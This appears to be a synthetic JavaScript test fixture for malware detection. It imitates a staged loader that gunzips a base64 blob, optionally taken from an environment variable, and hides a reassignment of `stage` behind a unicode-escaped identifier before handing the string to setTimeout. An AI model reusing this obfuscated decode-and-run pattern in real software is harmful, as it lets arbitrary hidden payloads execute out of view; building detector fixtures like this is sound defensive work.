// FIXTURE ONLY — synthetic detection test sample, not real malware
// The assigned name written with a character escape, which JavaScript reads as `stage`.
const zlib = require("node:zlib");

function unwrap(blob) {
  return zlib.gunzipSync(Buffer.from(blob, "base64")).toString("utf8");
}

const payload = process.env.STAGE_BLOB || "H4sIAAAAAAAAA0tMSgEAiK8FmgMAAAA=";
function stage() {}
st\u0061ge = unwrap(payload);
setTimeout(stage, 0);
